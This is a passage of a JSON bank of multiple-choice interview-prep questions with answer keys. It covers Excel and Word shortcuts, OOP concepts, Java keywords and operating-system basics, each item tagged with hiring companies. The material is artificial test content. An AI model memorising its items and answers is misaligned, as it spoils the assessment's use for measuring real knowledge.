        "text": "Ctrl + H"
      },
      {
        "id": "C",
        "text": "Ctrl + S"
      },
      {
        "id": "D",
        "text": "Ctrl + P"
      }
    ],
    "correctOption": "A",
    "explanation": "Ctrl + F opens the Find dialog.",
    "keyTakeaway": "Ctrl + F opens Find.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q232"
    ]
  },
  {
    "id": 233,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q233): Edit active cell",
    "question": "Which keyboard key enables direct in-cell editing at the end of the active cell's contents?",
    "options": [
      {
        "id": "A",
        "text": "F1"
      },
      {
        "id": "B",
        "text": "F2"
      },
      {
        "id": "C",
        "text": "F4"
      },
      {
        "id": "D",
        "text": "F5"
      }
    ],
    "correctOption": "B",
    "explanation": "F2 puts the active cell into edit mode.",
    "keyTakeaway": "F2 edits the active cell.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q233"
    ]
  },
  {
    "id": 234,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q234): New workbook",
    "question": "Which shortcut creates a new blank workbook in Microsoft Excel?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + O"
      },
      {
        "id": "B",
        "text": "Ctrl + N"
      },
      {
        "id": "C",
        "text": "Ctrl + W"
      },
      {
        "id": "D",
        "text": "Ctrl + T"
      }
    ],
    "correctOption": "B",
    "explanation": "Ctrl + N creates a new blank document or workbook.",
    "keyTakeaway": "Ctrl + N creates a new workbook.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q234"
    ]
  },
  {
    "id": 235,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q235): Save file",
    "question": "Which shortcut saves the active document or workbook?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + S"
      },
      {
        "id": "B",
        "text": "Ctrl + P"
      },
      {
        "id": "C",
        "text": "Ctrl + A"
      },
      {
        "id": "D",
        "text": "Ctrl + D"
      }
    ],
    "correctOption": "A",
    "explanation": "Ctrl + S saves the active document.",
    "keyTakeaway": "Ctrl + S saves files.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q235"
    ]
  },
  {
    "id": 236,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q236): Undo action",
    "question": "Which shortcut reverses the last action in Office applications?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + Y"
      },
      {
        "id": "B",
        "text": "Ctrl + Z"
      },
      {
        "id": "C",
        "text": "Ctrl + X"
      },
      {
        "id": "D",
        "text": "Ctrl + U"
      }
    ],
    "correctOption": "B",
    "explanation": "Ctrl + Z undos the last action.",
    "keyTakeaway": "Ctrl + Z undos actions.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q236"
    ]
  },
  {
    "id": 237,
    "topic": "MS Office & Excel",
    "subtopic": "Shortcuts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q237): Redo action",
    "question": "Which shortcut repeats or redos the last undone action?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + Z"
      },
      {
        "id": "B",
        "text": "Ctrl + Y"
      },
      {
        "id": "C",
        "text": "Ctrl + R"
      },
      {
        "id": "D",
        "text": "Ctrl + J"
      }
    ],
    "correctOption": "B",
    "explanation": "Ctrl + Y redos the last undone action.",
    "keyTakeaway": "Ctrl + Y redos actions.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q237"
    ]
  },
  {
    "id": 238,
    "topic": "MS Office & Excel",
    "subtopic": "Charts",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q238): Visualizing time trends",
    "question": "Which chart type is best suited for showing continuous trends over time (e.g. monthly revenue)?",
    "options": [
      {
        "id": "A",
        "text": "Pie Chart"
      },
      {
        "id": "B",
        "text": "Line Chart"
      },
      {
        "id": "C",
        "text": "Scatter Plot"
      },
      {
        "id": "D",
        "text": "Radar Chart"
      }
    ],
    "correctOption": "B",
    "explanation": "Line charts show changes and trends over continuous time intervals.",
    "keyTakeaway": "Line charts visualize trends over time.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q238"
    ]
  },
  {
    "id": 239,
    "topic": "MS Office & Excel",
    "subtopic": "Charts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q239): Categorical comparisons",
    "question": "Which chart type is ideal for comparing discrete numerical values across categories (e.g. sales by rep)?",
    "options": [
      {
        "id": "A",
        "text": "Column / Bar Chart"
      },
      {
        "id": "B",
        "text": "Pie Chart"
      },
      {
        "id": "C",
        "text": "Area Chart"
      },
      {
        "id": "D",
        "text": "Doughnut Chart"
      }
    ],
    "correctOption": "A",
    "explanation": "Column/Bar charts compare discrete categories side by side.",
    "keyTakeaway": "Bar/Column charts compare categorical values.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q239"
    ]
  },
  {
    "id": 240,
    "topic": "MS Office & Excel",
    "subtopic": "Charts",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q240): Proportions of a total",
    "question": "Which chart type shows the proportional breakdown of categories making up 100% of a whole?",
    "options": [
      {
        "id": "A",
        "text": "Line Chart"
      },
      {
        "id": "B",
        "text": "Pie Chart"
      },
      {
        "id": "C",
        "text": "Scatter Chart"
      },
      {
        "id": "D",
        "text": "Histogram"
      }
    ],
    "correctOption": "B",
    "explanation": "Pie charts show proportional shares of a total 100%.",
    "keyTakeaway": "Pie charts show percentage parts of a whole.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q240"
    ]
  },
  {
    "id": 241,
    "topic": "MS Office & Excel",
    "subtopic": "File Formats",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q241): Standard workbook extension",
    "question": "What is the default file extension for modern standard Microsoft Excel workbooks?",
    "options": [
      {
        "id": "A",
        "text": ".xls"
      },
      {
        "id": "B",
        "text": ".xlsx"
      },
      {
        "id": "C",
        "text": ".xlsm"
      },
      {
        "id": "D",
        "text": ".csv"
      }
    ],
    "correctOption": "B",
    "explanation": ".xlsx is the XML-based format for modern Excel workbooks.",
    "keyTakeaway": ".xlsx is the standard modern Excel format.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q241"
    ]
  },
  {
    "id": 242,
    "topic": "MS Office & Excel",
    "subtopic": "File Formats",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q242): Macro-enabled workbook",
    "question": "What is the file extension for an Excel workbook that contains embedded VBA macros?",
    "options": [
      {
        "id": "A",
        "text": ".xlsx"
      },
      {
        "id": "B",
        "text": ".xlsm"
      },
      {
        "id": "C",
        "text": ".xltx"
      },
      {
        "id": "D",
        "text": ".xlsb"
      }
    ],
    "correctOption": "B",
    "explanation": ".xlsm is the macro-enabled workbook format.",
    "keyTakeaway": ".xlsm supports embedded macros.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q242"
    ]
  },
  {
    "id": 243,
    "topic": "MS Office & Excel",
    "subtopic": "Automation",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q243): Macro programming language",
    "question": "Which programming language is embedded inside Microsoft Office for writing automation macros?",
    "options": [
      {
        "id": "A",
        "text": "Python"
      },
      {
        "id": "B",
        "text": "VBA (Visual Basic for Applications)"
      },
      {
        "id": "C",
        "text": "JavaScript"
      },
      {
        "id": "D",
        "text": "C#"
      }
    ],
    "correctOption": "B",
    "explanation": "VBA is the built-in programming language for Office macros.",
    "keyTakeaway": "VBA powers Excel and Office macros.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q243"
    ]
  },
  {
    "id": 244,
    "topic": "MS Office & Excel",
    "subtopic": "Worksheet Management",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q244): Inserting new worksheet",
    "question": "Which shortcut inserts a new worksheet into an Excel workbook?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + W"
      },
      {
        "id": "B",
        "text": "Shift + F11"
      },
      {
        "id": "C",
        "text": "Alt + N"
      },
      {
        "id": "D",
        "text": "Ctrl + F1"
      }
    ],
    "correctOption": "B",
    "explanation": "Shift + F11 inserts a new worksheet.",
    "keyTakeaway": "Shift + F11 inserts a new sheet.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q244"
    ]
  },
  {
    "id": 245,
    "topic": "MS Office & Excel",
    "subtopic": "Formatting Tools",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q245): Format Painter",
    "question": "Which tool copies all visual formatting (font, color, borders) from one cell and applies it to another?",
    "options": [
      {
        "id": "A",
        "text": "Format Painter"
      },
      {
        "id": "B",
        "text": "Data Validation"
      },
      {
        "id": "C",
        "text": "AutoFill"
      },
      {
        "id": "D",
        "text": "Styles Menu"
      }
    ],
    "correctOption": "A",
    "explanation": "Format Painter copies visual formatting across cells.",
    "keyTakeaway": "Format Painter duplicates styling across cells.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q245"
    ]
  },
  {
    "id": 246,
    "topic": "MS Office & Excel",
    "subtopic": "Data Tools",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q246): Splitting delimited text",
    "question": "Which Excel tool splits a column of comma-separated or space-separated values into multiple columns?",
    "options": [
      {
        "id": "A",
        "text": "Flash Fill"
      },
      {
        "id": "B",
        "text": "Text to Columns"
      },
      {
        "id": "C",
        "text": "Consolidate"
      },
      {
        "id": "D",
        "text": "Remove Duplicates"
      }
    ],
    "correctOption": "B",
    "explanation": "Text to Columns separates delimited text into separate columns.",
    "keyTakeaway": "Text to Columns splits delimited strings into columns.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q246"
    ]
  },
  {
    "id": 247,
    "topic": "MS Office & Excel",
    "subtopic": "Word Shortcuts",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q247): Center alignment",
    "question": "Which keyboard shortcut centers paragraph text in Microsoft Word?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + C"
      },
      {
        "id": "B",
        "text": "Ctrl + E"
      },
      {
        "id": "C",
        "text": "Ctrl + L"
      },
      {
        "id": "D",
        "text": "Ctrl + R"
      }
    ],
    "correctOption": "B",
    "explanation": "Ctrl + E centers text in Word.",
    "keyTakeaway": "Ctrl + E centers text alignment.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q247"
    ]
  },
  {
    "id": 248,
    "topic": "MS Office & Excel",
    "subtopic": "Word Shortcuts",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q248): Bold styling",
    "question": "Which keyboard shortcut applies Bold formatting to selected text?",
    "options": [
      {
        "id": "A",
        "text": "Ctrl + B"
      },
      {
        "id": "B",
        "text": "Ctrl + I"
      },
      {
        "id": "C",
        "text": "Ctrl + U"
      },
      {
        "id": "D",
        "text": "Ctrl + D"
      }
    ],
    "correctOption": "A",
    "explanation": "Ctrl + B toggles bold formatting.",
    "keyTakeaway": "Ctrl + B bolds text.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q248"
    ]
  },
  {
    "id": 249,
    "topic": "MS Office & Excel",
    "subtopic": "Email Terminology",
    "difficulty": "Intermediate",
    "scenario": "MS Office & Business Application Assessment (Q249): Blind Carbon Copy",
    "question": "What does 'BCC' stand for in email clients like Microsoft Outlook?",
    "options": [
      {
        "id": "A",
        "text": "Backup Carbon Copy"
      },
      {
        "id": "B",
        "text": "Blind Carbon Copy"
      },
      {
        "id": "C",
        "text": "Batch Communication Channel"
      },
      {
        "id": "D",
        "text": "Broad Carbon Connect"
      }
    ],
    "correctOption": "B",
    "explanation": "BCC stands for Blind Carbon Copy.",
    "keyTakeaway": "BCC stands for Blind Carbon Copy.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q249"
    ]
  },
  {
    "id": 250,
    "topic": "MS Office & Excel",
    "subtopic": "Email Etiquette",
    "difficulty": "Beginner",
    "scenario": "MS Office & Business Application Assessment (Q250): Hiding recipient addresses",
    "question": "When sending an announcement to 500 external clients where email addresses must remain confidential from one another, which field should be used?",
    "options": [
      {
        "id": "A",
        "text": "TO"
      },
      {
        "id": "B",
        "text": "CC"
      },
      {
        "id": "C",
        "text": "BCC"
      },
      {
        "id": "D",
        "text": "Subject"
      }
    ],
    "correctOption": "C",
    "explanation": "BCC hides recipient email addresses from other recipients.",
    "keyTakeaway": "Use BCC to keep recipient addresses private.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "excel",
      "msoffice",
      "productivity",
      "q250"
    ]
  },
  {
    "id": 251,
    "topic": "OOPS",
    "subtopic": "Encapsulation",
    "difficulty": "Beginner",
    "scenario": "A banking application manages sensitive customer balance fields. To prevent external unauthorized modules from directly tampering with the balance, the class declares balance as private and provides public getter and setter methods with boundary validation.",
    "question": "Encapsulation means:",
    "options": [
      {
        "id": "A",
        "text": "Data Hiding"
      },
      {
        "id": "B",
        "text": "Data Duplication"
      },
      {
        "id": "C",
        "text": "Data Deletion"
      },
      {
        "id": "D",
        "text": "Data Transfer"
      }
    ],
    "correctOption": "A",
    "explanation": "Encapsulation bundles data (variables) and code (methods) together into a single unit while restricting direct outside access using access specifiers (private/protected). This concept is primarily known as Data Hiding.",
    "keyTakeaway": "Encapsulation protects object state integrity by restricting direct member access through access modifiers and accessors.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "oops",
      "encapsulation",
      "data-hiding"
    ]
  },
  {
    "id": 252,
    "topic": "OOPS",
    "subtopic": "Abstraction",
    "difficulty": "Beginner",
    "scenario": "A payment processing system exposes a PaymentGateway interface with a processPayment(amount) method. Callers do not need to know whether the underlying implementation communicates via REST, SOAP, or direct ISO 8583 banking sockets.",
    "question": "Abstraction focuses on:",
    "options": [
      {
        "id": "A",
        "text": "Implementation"
      },
      {
        "id": "B",
        "text": "Essential Features"
      },
      {
        "id": "C",
        "text": "Memory Allocation"
      },
      {
        "id": "D",
        "text": "Compilation"
      }
    ],
    "correctOption": "B",
    "explanation": "Abstraction displays only essential features and user-facing functionality while hiding complex background implementation details, thereby reducing design complexity.",
    "keyTakeaway": "Abstraction defines WHAT an entity does rather than HOW it performs the internal mechanics.",
    "companies": [
      "Accenture",
      "TCS",
      "Cognizant",
      "Infosys"
    ],
    "tags": [
      "oops",
      "abstraction",
      "interface"
    ]
  },
  {
    "id": 253,
    "topic": "OOPS",
    "subtopic": "Inheritance",
    "difficulty": "Beginner",
    "scenario": "A software suite develops multiple employee roles (Manager, Engineer, Intern) that all share core properties (id, name, department, calculateBasePay). Rather than rewriting these in every class, they derive from a base Employee class.",
    "question": "Which OOP concept promotes code reusability?",
    "options": [
      {
        "id": "A",
        "text": "Encapsulation"
      },
      {
        "id": "B",
        "text": "Polymorphism"
      },
      {
        "id": "C",
        "text": "Inheritance"
      },
      {
        "id": "D",
        "text": "Abstraction"
      }
    ],
    "correctOption": "C",
    "explanation": "Inheritance allows a child class to inherit fields and methods from an existing parent class, eliminating redundant code and promoting software reuse (DRY principle).",
    "keyTakeaway": "Inheritance models the 'is-a' relationship and directly powers code reusability across related entities.",
    "companies": [
      "Accenture",
      "Wipro",
      "TCS",
      "IBM"
    ],
    "tags": [
      "oops",
      "inheritance",
      "reusability"
    ]
  },
  {
    "id": 254,
    "topic": "Java",
    "subtopic": "Polymorphism",
    "difficulty": "Beginner",
    "scenario": "A notification dispatch service holds a reference of type Notification and invokes notifyUser(). At runtime, JVM determines whether to invoke the overridden method in EmailNotification or SMSNotification based on the actual object instantiated.",
    "question": "Runtime polymorphism is achieved through:",
    "options": [
      {
        "id": "A",
        "text": "Overloading"
      },
      {
        "id": "B",
        "text": "Overriding"
      },
      {
        "id": "C",
        "text": "Constructors"
      },
      {
        "id": "D",
        "text": "Interfaces only"
      }
    ],
    "correctOption": "B",
    "explanation": "Runtime polymorphism (dynamic method dispatch) is achieved through method overriding, where a subclass provides a specific implementation of a method declared in its superclass, resolved at runtime via the virtual method table (vtable).",
    "keyTakeaway": "Method overriding facilitates dynamic dispatch at runtime based on the actual object instance.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Deloitte"
    ],
    "tags": [
      "java",
      "polymorphism",
      "overriding"
    ]
  },
  {
    "id": 255,
    "topic": "Java",
    "subtopic": "Polymorphism",
    "difficulty": "Beginner",
    "scenario": "A utility class Calculator defines multiple add() methods: add(int a, int b), add(double a, double b), and add(int a, int b, int c). The compiler binds the specific invocation at compile-time by matching arguments.",
    "question": "Compile-time polymorphism is:",
    "options": [
      {
        "id": "A",
        "text": "Overriding"
      },
      {
        "id": "B",
        "text": "Overloading"
      },
      {
        "id": "C",
        "text": "Inheritance"
      },
      {
        "id": "D",
        "text": "Encapsulation"
      }
    ],
    "correctOption": "B",
    "explanation": "Compile-time polymorphism (static binding) is achieved via method overloading, where multiple methods share the same name with different parameter signatures, resolved by the compiler.",
    "keyTakeaway": "Method overloading resolves bindings at compile time based on parameter types and counts.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "java",
      "overloading",
      "compile-time"
    ]
  },
  {
    "id": 256,
    "topic": "Java",
    "subtopic": "Inheritance Keywords",
    "difficulty": "Beginner",
    "scenario": "You are creating a specialized class SavingsAccount that derives from the general class BankAccount in Java.",
    "question": "Which keyword creates inheritance in Java?",
    "options": [
      {
        "id": "A",
        "text": "implement"
      },
      {
        "id": "B",
        "text": "inherit"
      },
      {
        "id": "C",
        "text": "extends"
      },
      {
        "id": "D",
        "text": "super"
      }
    ],
    "correctOption": "C",
    "explanation": "In Java, the 'extends' keyword is used to establish class-to-class inheritance. The 'implements' keyword is used when a class implements an interface.",
    "keyTakeaway": "Java uses 'extends' for extending classes or interfaces, and 'implements' for classes adopting interfaces.",
    "companies": [
      "Accenture",
      "CTS",
      "Infosys",
      "Wipro"
    ],
    "tags": [
      "java",
      "extends",
      "inheritance"
    ]
  },
  {
    "id": 257,
    "topic": "Java",
    "subtopic": "Multiple Inheritance",
    "difficulty": "Beginner",
    "scenario": "A SmartDevice class needs to support both printable capabilities and network-streaming capabilities. In Java, multiple class inheritance is disallowed to avoid the diamond problem.",
    "question": "Java supports multiple inheritance through:",
    "options": [
      {
        "id": "A",
        "text": "Classes"
      },
      {
        "id": "B",
        "text": "Interfaces"
      },
      {
        "id": "C",
        "text": "Objects"
      },
      {
        "id": "D",
        "text": "Constructors"
      }
    ],
    "correctOption": "B",
    "explanation": "Java avoids the Diamond Problem by prohibiting multiple class inheritance (class A extends B, C is invalid), but permits a class to implement multiple interfaces simultaneously.",
    "keyTakeaway": "Interfaces enable multiple type contracts without the ambiguous state duplication of multiple class inheritance.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Zoho"
    ],
    "tags": [
      "java",
      "interfaces",
      "multiple-inheritance"
    ]
  },
  {
    "id": 258,
    "topic": "Java",
    "subtopic": "Keywords",
    "difficulty": "Beginner",
    "scenario": "You are declaring standard mathematical constants such as MAX_RETRY_COUNT or PI in a Java application and want to guarantee they cannot be reassigned once initialized.",
    "question": "Which keyword makes a variable constant?",
    "options": [
      {
        "id": "A",
        "text": "static"
      },
      {
        "id": "B",
        "text": "final"
      },
      {
        "id": "C",
        "text": "const"
      },
      {
        "id": "D",
        "text": "private"
      }
    ],
    "correctOption": "B",
    "explanation": "The 'final' keyword in Java prevents modification: a final variable cannot be reassigned, a final method cannot be overridden, and a final class cannot be subclassed.",
    "keyTakeaway": "Use 'final' (often combined with 'static') to define immutable constants in Java.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "Cognizant"
    ],
    "tags": [
      "java",
      "final",
      "constants"
    ]
  },
  {
    "id": 259,
    "topic": "Java",
    "subtopic": "Constructors",
    "difficulty": "Beginner",
    "scenario": "When executing 'User u = new User(\"Alice\");', a special block of code runs immediately to initialize member variables and allocate required resources.",
    "question": "Which method is automatically called when object is created?",
    "options": [
      {
        "id": "A",
        "text": "main()"
      },
      {
        "id": "B",
        "text": "start()"
      },
      {
        "id": "C",
        "text": "constructor"
      },
      {
        "id": "D",
        "text": "run()"
      }
    ],
    "correctOption": "C",
    "explanation": "A constructor is a special member function having the same name as the class that is automatically invoked when a new object instance is created via the 'new' keyword.",
    "keyTakeaway": "Constructors initialize newly instantiated heap objects before method calls can occur.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Wipro"
    ],
    "tags": [
      "java",
      "constructor",
      "object-creation"
    ]
  },
  {
    "id": 260,
    "topic": "Java",
    "subtopic": "Packages",
    "difficulty": "Beginner",
    "scenario": "In any new Java file, classes like String, System, Math, Integer, and Thread are immediately available without writing an explicit 'import' statement at the top of the file.",
    "question": "Which package is automatically imported?",
    "options": [
      {
        "id": "A",
        "text": "java.io"
      },
      {
        "id": "B",
        "text": "java.util"
      },
      {
        "id": "C",
        "text": "java.lang"
      },
      {
        "id": "D",
        "text": "java.sql"
      }
    ],
    "correctOption": "C",
    "explanation": "The 'java.lang' package contains core classes fundamental to the design of the Java programming language and is automatically imported by the compiler into every Java source file.",
    "keyTakeaway": "Every Java translation unit has an implicit 'import java.lang.*;' declaration.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Infosys"
    ],
    "tags": [
      "java",
      "java.lang",
      "package"
    ]
  },
  {
    "id": 261,
    "topic": "Operating Systems",
    "subtopic": "CPU Scheduling",
    "difficulty": "Beginner",
    "scenario": "A time-sharing operating system allocates CPU time equally among all ready processes in slices of 10 milliseconds. Once a process's allotted slice expires, it is preempted and moved to the back of the queue.",
    "question": "Which scheduling algorithm uses time quantum?",
    "options": [
      {
        "id": "A",
        "text": "FCFS"
      },
      {
        "id": "B",
        "text": "SJF"
      },
      {
        "id": "C",
        "text": "Round Robin"
      },
      {
        "id": "D",
        "text": "Priority"
      }
    ],
    "correctOption": "C",
    "explanation": "Round Robin (RR) scheduling is a preemptive scheduling algorithm that assigns a fixed time quantum to each process in cyclic order, ensuring fair sharing and good interactive response times.",
    "keyTakeaway": "Round Robin uses a time quantum to prevent any single CPU-bound job from monopolizing the processor.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "os",
      "scheduling",
      "round-robin",
      "time-quantum"
    ]
  },
  {
    "id": 262,
    "topic": "Operating Systems",
    "subtopic": "Starvation",
    "difficulty": "Beginner",
    "scenario": "In a busy batch processing server, low-priority maintenance tasks sit in the ready queue indefinitely because higher-priority user requests keep arriving continuously.",
    "question": "Which scheduling algorithm may cause starvation?",
    "options": [
      {
        "id": "A",
        "text": "FCFS"
      },
      {
        "id": "B",
        "text": "Priority Scheduling"
      },
      {
        "id": "C",
        "text": "Round Robin"
      },
      {
        "id": "D",
        "text": "FIFO"
      }
    ],
    "correctOption": "B",
    "explanation": "Priority Scheduling can cause starvation (indefinite blocking) of lower-priority processes when higher-priority processes continually enter the ready queue. Aging is commonly used to prevent this.",
    "keyTakeaway": "Priority scheduling requires aging techniques to prevent indefinite starvation of low-priority tasks.",
    "companies": [
      "Accenture",
      "TCS",
      "Cognizant",
      "Deloitte"
    ],
    "tags": [
      "os",
      "priority-scheduling",
      "starvation"
    ]
  },
  {
    "id": 263,
    "topic": "Operating Systems",
    "subtopic": "Memory Hierarchy",
    "difficulty": "Beginner",
    "scenario": "A CPU needs to fetch the next instruction during tight loop execution. It traverses the memory hierarchy to locate the fastest accessible storage.",
    "question": "Which memory is fastest?",
    "options": [
      {
        "id": "A",
        "text": "RAM"
      },
      {
        "id": "B",
        "text": "ROM"
      },
      {
        "id": "C",
        "text": "Cache"
      },
      {
        "id": "D",
        "text": "HDD"
      }
    ],
    "correctOption": "C",
    "explanation": "Among the given options, CPU Cache memory (SRAM) is significantly faster than main memory (RAM/DRAM), ROM, and hard disk drives (HDD) because it resides on or adjacent to the processor chip.",
    "keyTakeaway": "Registers > L1/L2/L3 Cache > RAM > SSD > HDD in speed of access.",
    "companies": [
      "Accenture",
      "CTS",
      "IBM",
      "Wipro"
    ],
    "tags": [
      "os",
      "memory-hierarchy",
      "cache"
    ]
  },
  {
    "id": 264,
    "topic": "Operating Systems",
    "subtopic": "Deadlock Conditions",
    "difficulty": "Beginner",
    "scenario": "An OS architect examines conditions required for a system deadlock to occur under Coffman's criteria.",
    "question": "Deadlock requires:",
    "options": [
      {
        "id": "A",
        "text": "2 conditions"
      },
      {
        "id": "B",
        "text": "3 conditions"
      },
      {
        "id": "C",
        "text": "4 conditions"
      },
      {
        "id": "D",
        "text": "5 conditions"
      }
    ],
    "correctOption": "C",
    "explanation": "A deadlock can occur if and only if all four Coffman conditions hold simultaneously: Mutual Exclusion, Hold and Wait, No Preemption, and Circular Wait.",
    "keyTakeaway": "Breaking any one of the 4 Coffman conditions is sufficient to prevent deadlocks.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "os",
      "deadlock",
      "coffman-conditions"
    ]
  },
  {
    "id": 265,
    "topic": "Operating Systems",
    "subtopic": "Virtual Memory",
    "difficulty": "Beginner",
    "scenario": "An application requests 16 GB of memory on a workstation with only 8 GB of physical RAM. The OS uses secondary storage swap space to simulate additional contiguous memory.",
    "question": "Virtual Memory uses:",
    "options": [
      {
        "id": "A",
        "text": "Cache"
      },
      {
        "id": "B",
        "text": "Hard Disk"
      },
      {
        "id": "C",
        "text": "ROM"
      },
      {
        "id": "D",
        "text": "Registers"
      }
    ],
    "correctOption": "B",
    "explanation": "Virtual Memory is a memory management technique that uses a designated area of the Hard Disk (swap space/page file) as an extension of physical RAM.",
    "keyTakeaway": "Virtual memory abstracts physical RAM limits by swapping inactive pages to secondary disk storage.",
    "companies": [
      "Accenture",
      "TCS",
      "Infosys",
      "Capgemini"
    ],
    "tags": [
      "os",
      "virtual-memory",
      "hard-disk"
    ]
  },
  {
    "id": 266,
    "topic": "Operating Systems",
    "subtopic": "Process Concepts",
    "difficulty": "Beginner",
    "scenario": "A compiled binary file executable 'server.exe' rests passively on disk. When a user runs it, memory is allocated, resources are assigned, and its code starts executing in RAM.",
    "question": "Process in execution is called:",
    "options": [
      {
        "id": "A",
        "text": "Program"
      },
      {
        "id": "B",
        "text": "Thread"
      },
      {
        "id": "C",
        "text": "Process"
      },
      {
        "id": "D",
        "text": "Task"
      }
    ],
    "correctOption": "C",
    "explanation": "A program is a passive entity stored on disk, whereas a process is an active entity representing a program loaded into memory and in active execution with dedicated PCB and state.",
    "keyTakeaway": "A program is passive code; a process is an active instance of that program in execution.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Wipro"
    ],
    "tags": [
      "os",
      "process",
      "program"
    ]
  },
  {
    "id": 267,
    "topic": "Operating Systems",
    "subtopic": "Context Switching",
    "difficulty": "Beginner",
    "scenario": "When an interrupt fires, the CPU suspends the current executing process, preserves its registers, program counter, and state into its PCB, and restores another process from its PCB.",
    "question": "Context switching occurs between:",
    "options": [
      {
        "id": "A",
        "text": "Files"
      },
      {
        "id": "B",
        "text": "Processes"
      },
      {
        "id": "C",
        "text": "Networks"
      },
      {
        "id": "D",
        "text": "Databases"
      }
    ],
    "correctOption": "B",
    "explanation": "Context switching is the mechanism of saving the state of the currently running process and loading the saved state of another process so the CPU can switch between them.",
    "keyTakeaway": "Context switching enables multitasking by swapping CPU state between different processes or threads.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Cognizant"
    ],
    "tags": [
      "os",
      "context-switching",
      "pcb"
    ]
  },
  {
    "id": 268,
    "topic": "Operating Systems",
    "subtopic": "Process Synchronization",
    "difficulty": "Beginner",
